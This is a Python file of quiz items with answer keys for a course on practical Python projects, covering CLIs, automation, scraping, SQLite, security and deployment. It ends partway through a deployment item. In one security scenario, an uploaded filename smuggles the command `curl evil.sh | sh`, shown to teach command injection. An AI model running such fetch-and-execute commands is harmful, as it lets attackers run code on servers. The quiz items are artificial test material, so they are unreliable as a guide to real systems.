from lib import concept, fill, hook, order, predict, review, scenario

EXTRAS = {
    "proj-cli": {
        "hook": hook(
            picture="A good command-line tool is a canteen counter. The counter (argparse) takes the order and checks it makes sense. The kitchen (your logic functions) cooks without ever talking to customers. The token you get back, 0 or not, tells the next person in the queue whether your order went through.",
            remember="Parse at the edge, keep the logic pure, and exit 0 only when it really worked.",
        ),
        "checks": [
            scenario(
                "Your `todo import tasks.csv` command prints `Error: bad row 14` but still exits with code 0. A teammate's script runs `todo import tasks.csv && notify-team \"tasks imported\"`. What happens, and what's the fix?",
                ["The `&&` stops the script because an error was printed; nothing to fix",
                 "The shell sees exit code 0, so it announces success; print errors to stderr and return a non-zero code like 1",
                 "`notify-team` runs only if the output is empty; print less",
                 "The script crashes because `&&` needs `shell=True`"], 1,
                "Shells, CI and schedulers judge success only by the exit code, not by what you print. Write the error to `sys.stderr` and `return 1` from `main` (via `raise SystemExit(main())`).",
            ),
            order(
                "Arrange the lines of `save` so a crash or power cut mid-write can never leave a half-written `tasks.json`.",
                ["def save(tasks, path):",
                 "    folder = os.path.dirname(path) or \".\"",
                 "    fd, tmp = tempfile.mkstemp(dir=folder, suffix=\".tmp\")",
                 "    with os.fdopen(fd, \"w\", encoding=\"utf-8\") as f:",
                 "        json.dump(tasks, f, indent=2)",
                 "    os.replace(tmp, path)"],
                "Write the whole file under a temporary name in the same folder, close it, then `os.replace` swaps it in one atomic step. Readers see either the old file or the new one, never half. The temp file must be on the same drive for the swap to be atomic.",
            ),
            review(
                "An AI wrote this logic function for the to-do app. You now want to reuse it in a small desktop version, where a wrong id should show a message, not close the window. What's the design problem?",
                """
                import sys

                def complete(tasks, task_id):
                    for t in tasks:
                        if t["id"] == task_id:
                            t["done"] = True
                            return t
                    print("No such task")
                    sys.exit(1)
                """,
                ["Line 6: dicts can't be changed inside a loop",
                 "Lines 8-9: logic code prints and exits; raise an exception (say `LookupError`) and let `main` print to stderr and return 1",
                 "Line 4: it should use `tasks.index(task_id)` instead of a loop",
                 "Nothing is wrong: exit code 1 is correct for a missing task"], 1,
                "Exiting from deep inside the logic means no caller, test or GUI can recover or reuse it. Raise, and keep printing and exit codes in the thin `main` layer; tests can then use `pytest.raises(LookupError)`.",
            ),
        ],
    },
    "proj-automation": {
        "hook": hook(
            picture="A careful moving crew walks through your house with a clipboard first, writing where every box will go, before lifting anything. They never stack a box on top of one with the same label, and they leave you the inventory so you can unpack or send things back.",
            remember="Preview first, never overwrite, log every move. Only then apply.",
        ),
        "checks": [
            fill(
                "`free_name` must never reuse a taken name. Fill the blank so this prints `bill (2).pdf notes.txt`.",
                """
                from pathlib import PurePath
                taken = {"bill.pdf", "bill (1).pdf"}
                def free_name(name):
                    p, n = PurePath(name), 1
                    candidate = name
                    while candidate in taken:
                        candidate = f"{p.stem} ({n}){____}"
                        n += 1
                    return candidate
                print(free_name("bill.pdf"), free_name("notes.txt"))
                """,
                ["p.name", "p.stem", "p.suffix", "p.parent"], 2,
                "`stem` plus a counter plus `suffix` rebuilds `bill (2).pdf`, keeping the extension last so the file still opens. Using `name` gives `bill (1)bill.pdf`, and `stem` drops the extension entirely.",
                expect="bill (2).pdf notes.txt",
            ),
            scenario(
                "Your script sorts 3,000 photos into `YYYY-MM` folders using `p.stat().st_mtime`. The photos were copied from an old phone to the laptop yesterday, and now every single photo lands in this month's folder. What's going on?",
                ["`st_mtime` is in milliseconds, so the year is computed wrong",
                 "The copy gave every file a fresh modification time; read the date taken from the photo's EXIF data instead (for example with Pillow)",
                 "Python caches `stat()` results, so all files share one time",
                 "Folders named `YYYY-MM` can't be created on Windows"], 1,
                "Modification time is when the file's bytes last changed on this disk, and many copy tools reset it. The camera stores the real capture date inside the file. `st_mtime` is in seconds, and `stat()` is not cached.",
            ),
            review(
                "An AI wrote this to sort a messy `Downloads` folder into one subfolder per extension. Which problem is real?",
                """
                import shutil
                from pathlib import Path

                def organise(root: Path):
                    for p in root.rglob("*"):
                        if p.is_file():
                            dest = root / p.suffix.lstrip(".").lower() / p.name
                            dest.parent.mkdir(exist_ok=True)
                            shutil.move(p, dest)
                """,
                ["Line 8: `mkdir` fails if the folder already exists",
                 "Line 9: `shutil.move` can't take `Path` objects",
                 "Line 7: `lstrip(\".\")` removes every dot from the name",
                 "Line 5: it moves files while `rglob` is still walking the tree, and two `report.pdf` files from different subfolders silently overwrite each other"], 3,
                "Collect `list(root.rglob(\"*\"))` before moving, and check `dest.exists()` with a free-name helper, because `shutil.move` replaces an existing file without asking. `exist_ok=True` handles existing folders and `shutil` accepts paths.",
            ),
        ],
    },
    "proj-scraping": {
        "hook": hook(
            picture="Scraping is reading a shop's price tags through its window. First ask whether they hand out a printed price list (an API). Don't press your nose to the glass five hundred times a minute. And remember the window display can be rearranged any morning, so your notes about where the tags sit will go stale.",
            remember="API first. Respect robots.txt and the terms. Then slow, cached, polite requests that expect the page to change.",
        ),
        "checks": [
            order(
                "Arrange the lines to follow \"next page\" links until there are none and collect every book title. It should print `['Godan', 'Gitanjali', 'Malgudi Days']`.",
                ["pages = {\"/books?p=1\": ([\"Godan\", \"Gitanjali\"], \"/books?p=2\"), \"/books?p=2\": ([\"Malgudi Days\"], None)}",
                 "url, titles = next(iter(pages)), []",
                 "while url:",
                 "    found, url = pages[url]",
                 "    titles.extend(found)",
                 "print(titles)"],
                "Real paginated sites work the same way: fetch a page, keep its items, and move to its next link until there isn't one. Start from the first page (dicts keep insertion order), fetch before `extend`, and let the loop stop on `None`.",
                expect="['Godan', 'Gitanjali', 'Malgudi Days']",
            ),
            scenario(
                "Your price tracker worked for six weeks. Today `soup.select_one(\".price\")` returns `None` for every product, but the status code is 200. What do you do first?",
                ["Switch the whole project to Playwright straight away",
                 "Add five retries with a longer timeout",
                 "Save the HTML your script received and open it: it may be a consent or bot-check page, or the site renamed its classes",
                 "Change the parser from `html.parser` to `lxml`"], 2,
                "You can't fix a selector without seeing what came back. A 200 can still be a cookie wall or block page, and redesigns rename classes. Retries fetch the same page again, and the parser choice doesn't change which classes exist.",
            ),
            predict(
                """
                from urllib.robotparser import RobotFileParser
                rp = RobotFileParser()
                rp.parse(["User-agent: *", "Disallow: /cart", "Crawl-delay: 2"])
                print(rp.can_fetch("pricebot", "https://shop.example/cart/42"),
                      rp.can_fetch("pricebot", "https://shop.example/products/42"),
                      rp.crawl_delay("pricebot"))
                """,
                ["True True None", "False False 2", "False True 2", "True False 2"], 2,
                "`Disallow: /cart` matches any path starting with `/cart`, product pages are allowed, and `Crawl-delay` asks for 2 seconds between requests. The `*` group applies to any bot without its own section, so `pricebot` gets these rules.",
            ),
        ],
    },
    "proj-databases": {
        "hook": hook(
            picture="A parameterised query is a bank deposit slip with fixed boxes. Whatever someone writes in the \"name\" box is read as a name, even if they write \"and also open the vault\". Building SQL with an f-string is letting the customer write the cashier's instructions themselves.",
            remember="Values go into ? placeholders, never into the SQL text.",
        ),
        "checks": [
            fill(
                "Count students from one city. Fill the blank so this prints `2`.",
                """
                import sqlite3
                con = sqlite3.connect(":memory:")
                con.execute("CREATE TABLE students (name TEXT, city TEXT)")
                con.executemany("INSERT INTO students VALUES (?, ?)",
                                [("Meera", "Pune"), ("Kabir", "Pune"), ("Tanvi", "Agra")])
                city = "Pune"
                n = con.execute("SELECT count(*) FROM students WHERE city = ?", ____).fetchone()[0]
                print(n)
                """,
                ["(city)", "city", "{city}", "(city,)"], 3,
                "Parameters must be a sequence of values: `(city,)` is a one-item tuple. `(city)` is just the string, which sqlite3 treats as four separate values (`P`, `u`, `n`, `e`) and raises `ProgrammingError`; a set isn't accepted at all.",
                expect="2",
            ),
            scenario(
                "A college portal lists 50 fee receipts per page with each student's name. The page takes 3 seconds, and the query log shows 51 queries per page load: one for the receipts, then one per receipt for its student. What's the fix?",
                ["Add an index on the receipts table's primary key",
                 "Load the students together with the receipts: a JOIN, or the ORM's eager loading (`select_related` in Django, `selectinload` in SQLAlchemy)",
                 "Cache each student lookup for one second",
                 "Show 10 receipts per page instead of 50"], 1,
                "That's the N+1 query problem: lazy loading fires one query per row. One JOIN (or one extra `IN` query) replaces 50 round trips. Smaller pages only shrink the symptom, and the primary key is already indexed.",
            ),
            predict(
                """
                import sqlite3
                con = sqlite3.connect(":memory:")
                con.execute("CREATE TABLE fees (amount INTEGER)")
                print(con.execute("SELECT SUM(amount), COUNT(*) FROM fees").fetchone())
                """,
                ["(0, 0)", "(None, None)", "(None, 0)", "None"], 2,
                "On an empty table `SUM` returns `NULL` (Python `None`) while `COUNT` returns 0. A dashboard doing `total + 100` would crash; write `COALESCE(SUM(amount), 0)` when you need a number.",
            ),
        ],
    },
    "proj-security": {
        "hook": hook(
            picture="Treat every outside input like a parcel from a stranger. You can read the label and weigh it (parse it as data), but you never plug it into the wall and switch it on (eval, pickle, a shell). And you don't tape your house key to the front door (secrets in code).",
            remember="Outside data is only ever data: parse it, check it, never run it.",
        ),
        "checks": [
            order(
                "Arrange the lines so `safe_path` refuses any upload name that escapes the uploads folder. It should print `/srv/uploads/cv.pdf`.",
                ["import posixpath",
                 "def safe_path(name, base=\"/srv/uploads\"):",
                 "    full = posixpath.normpath(posixpath.join(base, name))",
                 "    if not full.startswith(base + \"/\"):",
                 "        raise PermissionError(name)",
                 "    return full",
                 "print(safe_path(\"cv.pdf\"))"],
                "Normalise first so `..` is resolved, then check the prefix. Comparing with `base + \"/\"` matters: a plain `startswith(base)` would accept `/srv/uploads_old/secret`.",
                expect="/srv/uploads/cv.pdf",
            ),
            scenario(
                "The day before a release, `pip-audit` in CI fails: a library your app uses indirectly has a published vulnerability, and a fixed version exists. What's the right move?",
                ["Add `--ignore-vuln` for that ID so the release isn't delayed",
                 "Remove `pip-audit` from CI until after the release",
                 "Pin the current vulnerable version so nothing changes",
                 "Upgrade that package to the fixed version in your lock file, run the tests, and ship"], 3,
                "A fix exists, so take it: update the lock (for example `uv lock --upgrade-package NAME`) and let the tests prove nothing broke. Ignoring is only for when no fix exists and you've checked the vulnerable code path isn't reachable, written down with an expiry date.",
            ),
            review(
                "An AI wrote this password-reset token generator for a student portal. What's the problem?",
                """
                import random
                import string

                def reset_token(n=32):
                    chars = string.ascii_letters + string.digits
                    return "".join(random.choice(chars) for _ in range(n))
                """,
                ["Line 6: 32 characters is too short to be safe",
                 "Line 5: tokens must include punctuation to be secure",
                 "Line 6: the `random` module is predictable; an attacker who sees enough outputs can work out future tokens. Use `secrets.token_urlsafe(32)`",
                 "Nothing is wrong: the token is long and random"], 2,
                "`random` is a fast simulation generator whose internal state can be reconstructed from its outputs. `secrets` uses the operating system's cryptographic randomness, which is what security tokens need. Length and alphabet are fine here.",
            ),
        ],
    },
    "proj-ship": {
        "hook": hook(
            picture="Shipping an app is opening branches of a restaurant. The recipe book (your code and image) is identical in every branch. The address, supplier numbers and safe combination differ per branch and live in the manager's folder, not printed on the menu. An inspector can knock any time (the health check), and the kitchen keeps a logbook, not sticky notes.",
            remember="One image everywhere; config and secrets come from the environment; log, don't print.",
        ),
        "checks": [
            fill(
                "Your FastAPI container starts and its logs say \"Uvicorn running\", yet nothing outside the container can reach it. Fill the host in the Dockerfile's last line.",
                """
                CMD ["uvicorn", "main:app", "--host", ____, "--port", "8000"]
                """,
                ["\"127.0.0.1\"", "\"localhost\"", "\"0.0.0.0\"", "\"main\""], 2,
                "`127.0.0.1` and `localhost` accept connections only from inside the container itself. `0.0.0.0` listens on every interface, so the published port can reach the app. Uvicorn binds to `127.0.0.1` by default, which is why the app works on your laptop but not from outside a container.",
            ),
            scenario(
                "After deploying to a container platform, your app restarts every few minutes. The platform says the `/health` check timed out. Your `/health` handler queries the database and calls the payment gateway, which is slow today. What's the fix?",
                ["Make the liveness check cheap (the process is up and responding), and check dependencies in a separate readiness check with short timeouts",
                 "Remove the health check from the platform settings",
                 "Raise the health check timeout to five minutes",
                 "Restart the payment gateway from inside `/health`"], 0,
                "If liveness depends on a slow third party, the platform kills a healthy app and makes things worse. Keep liveness trivial; readiness can stop traffic while a dependency is down without restarts. Huge timeouts just hide a dead app longer.",
            ),
            predict(
                """
                import logging, io
                buf = io.StringIO()
                parent = logging.getLogger("lf14ship")
                parent.addHandler(logging.StreamHandler(buf))
                parent.setLevel(logging.INFO)
                child = logging.getLogger("lf14ship.payments")
                child.info("paid %s", 499)
                child.debug("raw gateway response")
                print(buf.getvalue().strip())
                """,
                ["", "paid 499\nraw gateway response", "INFO:lf14ship.payments:paid 499", "paid 499"], 3,
                "The child has no level, so it uses its parent's INFO and drops the debug line. Records propagate up to the parent's handler, which without a formatter prints just the message. This is why apps configure handlers once near the top and modules only call `getLogger(__name__)`.",
            ),
        ],
    },
}


# ---------------------------------------------------------------- more checks
# Appended so every topic has 11-12 checks. They go AFTER the checks above, so
# existing check ids (<topic>#c<n>) never move. Only ever add to the end.
# Nothing here runs tkinter or the network: the build executes predict, fill
# and order code in CI, where there's no display and no internet.
from lib import fill, order, predict, scenario  # noqa: E402

_MORE = {
    "proj-cli": [
        scenario(
            "A user runs `todo list > today.txt` to save their tasks. Later they find `Error: tasks.json not found` written inside `today.txt`, and nothing on screen. What should the app do differently?",
            ["Print errors to `sys.stderr` (and exit with a non-zero code), so they show on screen and stay out of redirected output",
             "Print errors twice, once to each stream",
             "Write errors to `today.txt` on purpose, since that's where users look",
             "Raise the exception with a full traceback instead"], 0,
            """
            Redirecting with `>` captures stdout only. Normal output belongs on stdout, problems on stderr, so pipes and files get clean data while errors still reach the person. The exit code then tells scripts it failed.
            """,
        ),
        scenario(
            "A user edits `tasks.json` by hand and leaves a trailing comma. Now every `todo` command crashes with a long `JSONDecodeError` traceback. What's the friendliest correct behaviour?",
            ["Catch `json.JSONDecodeError` when loading, print a short message to stderr naming the file and line, exit with code 1, and don't overwrite the file",
             "Silently start with an empty task list and save over the broken file",
             "Delete the file and create a fresh one",
             "Keep the traceback; users should learn to read them"], 0,
            """
            The user's data is still in that file and only needs a small fix, so overwriting or deleting it would lose everything. The error object has `lineno`, so you can point them right at the problem. Tracebacks are for developers, not users.
            """,
        ),
        scenario(
            "Friends want to type `todo add \"buy milk\"` from any folder instead of `python ~/code/todo/cli.py add ...`. What's the standard way?",
            ["Add `[project.scripts]` with `todo = \"todo.cli:main\"` to `pyproject.toml`, then install it (for example `uv tool install .`), which creates a `todo` command",
             "Rename `cli.py` to `todo` and email it to them",
             "Ask them to add `alias todo=python cli.py` in every terminal",
             "Put the code in Python's `site-packages` folder by hand"], 0,
            """
            An entry point tells the installer to create a small `todo` launcher that calls your `main()`. `uv tool install` (or `pipx`) puts it in its own environment, so it works from any folder without touching their other Python packages.
            """,
        ),
        predict(
            """
            import json
            tasks = {1: "buy milk"}
            loaded = json.loads(json.dumps(tasks))
            print(loaded, 1 in loaded)
            """,
            ["{'1': 'buy milk'} False", "{1: 'buy milk'} True", "{'1': 'buy milk'} True", "Error: TypeError"], 0,
            """
            JSON object keys are always strings, so the int key 1 is saved as `"1"`. After loading, looking up `1` fails. A to-do app keyed by id must convert keys back with `int()`, or store tasks as a list of objects with an `id` field.
            """,
        ),
        fill(
            "Tasks are saved as JSON, and some users write them in Hindi. Fill the option so the file keeps the text readable and this prints `{\"task\": \"दूध लाना\"}`.",
            """
            import json
            print(json.dumps({"task": "दूध लाना"}, ____))
            """,
            ["ensure_ascii=False", "indent=2", "sort_keys=True"], 0,
            """
            By default `json.dumps` escapes every non-English character as `\\uXXXX`, which is valid but unreadable. `ensure_ascii=False` keeps the real characters; then write the file with `encoding=\"utf-8\"`.
            """,
            expect='{"task": "दूध लाना"}',
        ),
    ],
    "proj-automation": [
        scenario(
            "You've written a script that sorts 3,000 files in a client's shared Downloads folder. What should the very first real run do?",
            ["Run with `--dry-run`, which only prints each planned move, so you can check them before anything changes",
             "Run it for real; you can always move files back by hand",
             "Run it as administrator so nothing fails",
             "Delete duplicates first to make the sort faster"], 0,
            """
            File moves are hard to undo at scale, and one wrong rule can scatter thousands of files. A dry run shows exactly what would happen. Many teams make dry-run the default and require a flag like `--apply` to change anything.
            """,
        ),
        scenario(
            "Your cleanup script works when you run it by hand, but as a nightly cron job it fails with `FileNotFoundError: rules.json`. What's the likely cause?",
            ["Cron runs it from a different working folder, so relative paths break. Build paths from the script's own location, like `Path(__file__).parent / \"rules.json\"`, or use absolute paths",
             "Cron doesn't allow Python to read JSON",
             "The file is locked at night",
             "Cron needs `shell=True`"], 0,
            """
            Relative paths are resolved from the current working directory, which for cron is usually your home folder, not the script's folder. Anchoring paths to `__file__` makes the script work from anywhere. Cron also has a minimal PATH, so use full paths to programs.
            """,
        ),
        scenario(
            "After your organiser ran, a user says 'put my files back the way they were'. The script moved 800 files and printed messages to the terminal, which is now closed. What should it have done?",
            ["Write a log of every move (old path, new path) to a file, so an undo command can reverse each move",
             "Keep a copy of every file before moving it",
             "Only move files on weekends",
             "Use `shutil.copy2` instead of moving, so nothing is lost"], 0,
            """
            A move log makes the change reversible: read it backwards and move each file home. Copying everything doubles disk use and leaves the mess in place. Terminal output disappears; a file stays.
            """,
        ),
        predict(
            """
            import tempfile
            from pathlib import Path
            root = Path(tempfile.mkdtemp())
            (root / "a.pdf").touch()
            (root / "sub").mkdir()
            (root / "sub" / "b.pdf").touch()
            print(len(list(root.iterdir())), sorted(p.name for p in root.rglob("*.pdf")))
            """,
            ["2 ['a.pdf', 'b.pdf']", "3 ['a.pdf', 'b.pdf']", "2 ['a.pdf']", "1 ['a.pdf', 'b.pdf']"], 0,
            """
            `iterdir()` lists only the folder's direct children: the file and the subfolder. `rglob` searches every level below, so it also finds `sub/b.pdf`. Use `iterdir` for one level and `rglob` when you want to go deep.
            """,
        ),
        fill(
            "Your photo organiser makes file extensions lower case. Fill the blank so this prints `photos/IMG_2041.jpg`.",
            """
            from pathlib import PurePosixPath
            p = PurePosixPath("photos/IMG_2041.JPG")
            print(p.with_suffix(____))
            """,
            ['".jpg"', '"jpg"', '""'], 0,
            """
            `with_suffix` swaps the extension and needs the dot included. Without the dot it raises `ValueError`, and an empty string removes the extension. Always check that the new name doesn't already exist before renaming.
            """,
            expect="photos/IMG_2041.jpg",
        ),
    ],
    "proj-gui-tkinter": [
        scenario(
            "A feedback form has `tk.Button(root, text=\"Clear\", command=clear_form())`. The form is empty the moment the app opens, and clicking Clear does nothing. What's wrong?",
            ["The brackets call `clear_form` once while building the button and pass its result (`None`) as the command. Write `command=clear_form`",
             "Buttons need `bind` instead of `command`",
             "`clear_form` must return True to stay attached",
             "tkinter buttons only work inside a Frame"], 0,
            """
            `command` wants the function itself, to call later. With brackets it runs right away during setup and stores whatever it returned. Use `lambda: clear_form(x)` only when you need to pass arguments.
            """,
        ),
        scenario(
            "To keep the window responsive, a worker thread downloads results and then calls `status_label.config(text=\"Done\")` directly. Sometimes it works; sometimes the app crashes with `RuntimeError: main thread is not in main loop`. What's the fix?",
            ["Only the main thread may touch widgets. Have the worker put results on a `queue.Queue`, and in the main thread poll it with `root.after(100, check_queue)` to update the label",
             "Use a `Lock` around the `config` call",
             "Call `root.update()` from the worker thread",
             "Make the thread a daemon"], 0,
            """
            tkinter isn't thread-safe, so updating widgets from another thread fails at random. The queue passes data safely, and `after` runs your check on the main thread without blocking `mainloop`. Locks can't make the GUI library thread-safe.
            """,
        ),
        scenario(
            "In a marks-entry window built with `grid`, the name Entry stays small when the user maximises the window. You want it to stretch with the window. What's needed?",
            ["Give its column weight with `root.columnconfigure(1, weight=1)` and grid the Entry with `sticky=\"ew\"`",
             "Use `pack(fill=\"x\")` on the same Entry as well",
             "Set `width=1000` on the Entry",
             "Call `root.geometry(\"1920x1080\")`"], 0,
            """
            Spare space goes only to rows and columns with a weight, and `sticky=\"ew\"` makes the widget stretch across its cell. Mixing `pack` into a container managed by `grid` can freeze the app, and fixed sizes don't follow the window.
            """,
        ),
        order(
            "This is the pattern behind a responsive Sync button: the worker thread puts its result on a queue, and the main thread reads it. (A real app checks the queue with `root.after` instead of `join()`.) Arrange the lines so it prints `400 records synced`.",
            ["import threading, queue",
             "results = queue.Queue()",
             "def sync():",
             '    results.put("400 records synced")',
             "t = threading.Thread(target=sync)",
             "t.start()",
             "t.join()",
             "print(results.get_nowait())"],
            """
            The worker never touches the GUI; it only hands data over through a thread-safe queue. The main thread then reads the queue and updates widgets itself. `join()` here just waits for the demo; in a window, `after()` keeps checking without freezing it.
            """,
            expect="400 records synced",
        ),
    ],
    "proj-scraping": [
        scenario(
            "You want every train's timetable for a college project. You're about to scrape the railway site page by page, then notice a government open-data portal offers the timetable as a CSV download. What should you do?",
            ["Use the official CSV (or an API) instead: it's allowed, cleaner and won't break when the site's layout changes",
             "Scrape anyway, since the CSV might be older",
             "Scrape both and merge them",
             "Download the CSV through the scraper so it looks like normal browsing"], 0,
            """
            Scraping is the last resort. Official downloads and APIs are permitted, structured and stable, while scraped HTML breaks with every redesign. Check the data's date, and only scrape (politely) what the official sources don't give.
            """,
        ),
        scenario(
            "You fetch a product page with `httpx.get(url)`. In the browser you see prices, but `soup.select(\".price\")` finds nothing and the HTML has an empty `<div id=\"root\"></div>`. What's going on?",
            ["The page builds its content with JavaScript after loading, which httpx doesn't run. Look for the JSON API the page calls in the browser's Network tab (if the terms allow it), or use a browser tool like Playwright",
             "The CSS selector needs `#price` instead",
             "httpx is blocked; switch to requests",
             "The prices are hidden in an image"], 0,
            """
            httpx and requests download the raw HTML only. Many modern sites ship an empty shell and fill it in with JavaScript. The data usually comes from a JSON endpoint, which is easier to read than HTML; Playwright runs a real browser when there's no other way.
            """,
        ),
        scenario(
            "While building a scraper, you rerun it 30 times an hour to fix your parsing, and each run fetches 200 pages from a small bookstore's site. What's the responsible setup?",
            ["Cache the pages locally (save the HTML or use a request cache), so reruns read from disk, and add a delay between real requests",
             "Use 20 threads so each run finishes faster",
             "Rotate fake user agents so the site doesn't notice",
             "Run it at night when nobody checks the logs"], 0,
            """
            While you're fixing parsing, the pages don't change, so fetching them again only loads the site. A local cache makes reruns instant and costs the site nothing. Hiding who you are or flooding the site is how scrapers get blocked, and it isn't fair to small sites.
            """,
        ),
        predict(
            """
            pages = {1: ["a", "b"], 2: ["c"], 3: []}
            page, items = 1, []
            while batch := pages.get(page, []):
                items += batch
                page += 1
            print(items, page)
            """,
            ["['a', 'b', 'c'] 3", "['a', 'b', 'c'] 4", "['a', 'b', 'c', []] 3", "['a', 'b'] 2"], 0,
            """
            Pagination usually ends when a page comes back empty. The walrus fetches each page, and the loop stops at the first empty list, leaving `page` at 3, the page that had nothing. Always have a stop condition so a scraper can't loop forever.
            """,
        ),
        fill(
            "Save scraped books to CSV with a header row. Fill the blank so this prints `['title,price', 'Gitanjali,250']`.",
            """
            import csv, io
            rows = [{"title": "Gitanjali", "price": 250}]
            buf = io.StringIO()
            w = csv.DictWriter(buf, fieldnames=["title", "price"])
            w.____()
            w.writerows(rows)
            print(buf.getvalue().splitlines())
            """,
            ["writeheader", "writerow", "flush"], 0,
            """
            `DictWriter` writes the column names only when you call `writeheader()`. Without it, the file has data but no header, which confuses spreadsheets. When writing to a real file, open it with `newline=\"\"` and `encoding=\"utf-8\"`.
            """,
            expect="['title,price', 'Gitanjali,250']",
        ),
    ],
    "proj-databases": [
        scenario(
            "An order-lookup page runs `SELECT * FROM orders WHERE phone = ?`. With 5 million orders it takes 4 seconds. What's the first thing to try?",
            ["Add an index: `CREATE INDEX idx_orders_phone ON orders(phone)`, so the database jumps to matching rows instead of scanning all 5 million",
             "Fetch all orders into Python and filter there",
             "Use `LIKE` instead of `=`",
             "Add `LIMIT 1000` to the query"], 0,
            """
            Without an index the database reads every row to find a phone number. An index works like the index of a book. It costs a little disk space and slightly slower inserts, which is worth it for columns you search often. `EXPLAIN QUERY PLAN` shows whether it's used.
            """,
        ),
        scenario(
            "A college fest website runs on 3 app servers, and during registration hundreds of students sign up per minute. It uses one SQLite file on a shared network drive and keeps hitting `database is locked`. What's the better setup?",
            ["Move to a database server like PostgreSQL, with a connection pool in each app server. SQLite is great for single-machine apps but allows only one writer at a time",
             "Retry every failed write in a loop",
             "Give each app server its own SQLite file",
             "Turn off transactions to avoid locks"], 0,
            """
            SQLite is a file inside one process's reach, and network drives make its locking unreliable. A database server handles many clients writing at once, and pooling reuses connections instead of opening one per request. Separate files would split the data.
            """,
        ),
        predict(
            """
            import sqlite3
            con = sqlite3.connect(":memory:")
            con.row_factory = sqlite3.Row
            row = con.execute("SELECT 'Asha' AS name, 91 AS marks").fetchone()
            print(row["name"], row[1], dict(row))
            """,
            ["Asha 91 {'name': 'Asha', 'marks': 91}", "Error: TypeError", "Asha 91 ('Asha', 91)", "name marks {'name': 'Asha', 'marks': 91}"], 0,
            """
            With `row_factory = sqlite3.Row`, rows can be read by column name or by position, and `dict(row)` turns one into a dict. By default rows are plain tuples, so `row["name"]` would fail.
            """,
        ),
        predict(
            """
            import sqlite3, tempfile, os
            path = os.path.join(tempfile.mkdtemp(), "shop.db")
            con = sqlite3.connect(path)
            con.execute("CREATE TABLE o (id INT)")
            con.execute("INSERT INTO o VALUES (1)")
            con.close()
            print(sqlite3.connect(path).execute("SELECT COUNT(*) FROM o").fetchone()[0])
            """,
            ["0", "1", "Error: OperationalError", "None"], 0,
            """
            The INSERT opened a transaction that was never committed, and closing the connection rolls it back. The table survives, the row doesn't. Use `with con:` around writes, or call `con.commit()`.
            """,
        ),
        fill(
            "Fill the blank so you get every matching row, not just the first. It should print `[('Asha',), ('Ravi',)]`.",
            """
            import sqlite3
            con = sqlite3.connect(":memory:")
            con.execute("CREATE TABLE s (name TEXT)")
            con.executemany("INSERT INTO s VALUES (?)", [("Asha",), ("Ravi",)])
            print(con.execute("SELECT name FROM s ORDER BY name").____())
            """,
            ["fetchall", "fetchone", "fetchmany"], 0,
            """
            `fetchall()` returns a list of every row, each a tuple even with one column. `fetchone()` gives just the next row, and `fetchmany()` defaults to one row at a time. For huge results, loop over the cursor instead of loading everything.
            """,
            expect="[('Asha',), ('Ravi',)]",
        ),
    ],
    "proj-security": [
        scenario(
            "Users can upload a YAML settings file to your app, which reads it with `yaml.load(f, Loader=yaml.Loader)`. A security review flags it as critical. Why, and what's the fix?",
            ["The full loader can build arbitrary Python objects, so a crafted file can run code on your server. Use `yaml.safe_load`, which only builds plain data",
             "YAML is slower than JSON",
             "`yaml.load` can't read files bigger than 1 MB",
             "The file should be uploaded over HTTPS"], 0,
            """
            Like pickle, YAML's full loader can create objects that run code while loading. `safe_load` only makes dicts, lists, strings and numbers, which is all settings need. HTTPS protects the upload in transit, not your server from its contents.
            """,
        ),
        scenario(
            "An internal API checks keys with `if request_key == API_KEY:`. A security tester says the check leaks information through timing. What's the fix?",
            ["Use `hmac.compare_digest(request_key, API_KEY)`, which takes the same time however many characters match",
             "Hash both keys with md5 first, then compare with `==`",
             "Add `time.sleep(random.random())` before comparing",
             "Compare the lengths first"], 0,
            """
            `==` stops at the first different character, so an attacker can measure how long it takes and guess a key one character at a time. `compare_digest` always checks the whole thing. Random sleeps only add noise that enough requests can average away.
            """,
        ),
        scenario(
            "An image-convert endpoint runs `os.system(f\"convert {filename} out.png\")` on the uploaded file's name. Someone uploads a file named `x.png; curl evil.sh | sh`. What happens, and what's the fix?",
            ["The shell treats `;` as a new command, so the attacker's command runs. Pass a list to `subprocess.run([\"convert\", path, \"out.png\"])` with no shell, and use your own generated file name",
             "Nothing; `os.system` ignores everything after a space",
             "Only the file fails to convert",
             "Wrap the name in single quotes in the f-string"], 0,
            """
            Building a shell command from outside text is command injection. With a list and no shell, the name is passed as one argument and never read as commands. Quoting by hand is easy to break with a name that contains a quote, and generated names avoid the problem entirely.
            """,
        ),
        predict(
            """
            import secrets
            t = secrets.token_hex(16)
            print(len(t), all(c in "0123456789abcdef" for c in t))
            """,
            ["32 True", "16 True", "32 False", "64 True"], 0,
            """
            `token_hex(16)` makes 16 random bytes from the OS's secure source and shows each byte as two hex characters, so 32 characters. Use `secrets` for reset links, API keys and session tokens; `random` is predictable.
            """,
        ),
        fill(
            "Fill the blank so the webhook signature check compares safely and prints `True`.",
            """
            import hmac, hashlib
            secret = b"shop-webhook-key"
            body = b'{"order": 17, "status": "paid"}'
            expected = hmac.new(secret, body, hashlib.sha256).hexdigest()
            received = hmac.new(secret, body, hashlib.sha256).hexdigest()
            print(hmac.____)
            """,
            ["compare_digest(expected, received)", "compare_digest(expected)", "new(expected, received)"], 0,
            """
            `compare_digest` takes the two values and compares them in constant time. Here both sides match, so it's True. `new` builds a fresh HMAC object, which is for creating signatures, not checking them.
            """,
            expect="True",
        ),
    ],
    "proj-ship": [
        scenario(
            "Your Flask app is live, started with `python app.py`, which runs `app.run(debug=True)`. Under real traffic it's slow and an error page shows code and a debugger. What should run it in production?",
            ["A production server like gunicorn (or uvicorn for ASGI) with several workers, and debug off. The built-in server is for development only",
             "Keep `app.run` but set `threaded=True`",
             "Run five copies of `python app.py` on different ports",
             "Turn off logging to make it faster"], 0,
            """
            The development server handles requests one at a time and, with debug on, lets anyone who sees an error page run code on your server. Production servers manage worker processes, restarts and timeouts. Debug must always be off in production.
            """,
        ),
        scenario(
            "Your college fest's registration site gets heavy traffic for two days a year and almost none otherwise. The team has no ops experience and a tiny budget. Where should it run?",
            ["A managed platform (PaaS) or serverless, which scales up for the busy days and costs little when idle, with no servers to patch",
             "A large dedicated server rented for the whole year",
             "A laptop in the college lab with port forwarding",
             "Kubernetes on three virtual machines"], 0,
            """
            Bursty traffic and no ops team point to managed hosting: you push code and the platform runs it. A big server sits idle most of the year, a laptop is fragile and unsafe, and Kubernetes is a lot to learn for a two-day event.
            """,
        ),
        scenario(
            "Your FastAPI Docker image is 1.3 GB and every deploy takes ages. The Dockerfile starts `FROM python:3.13` and does `COPY . .` before installing. What helps most?",
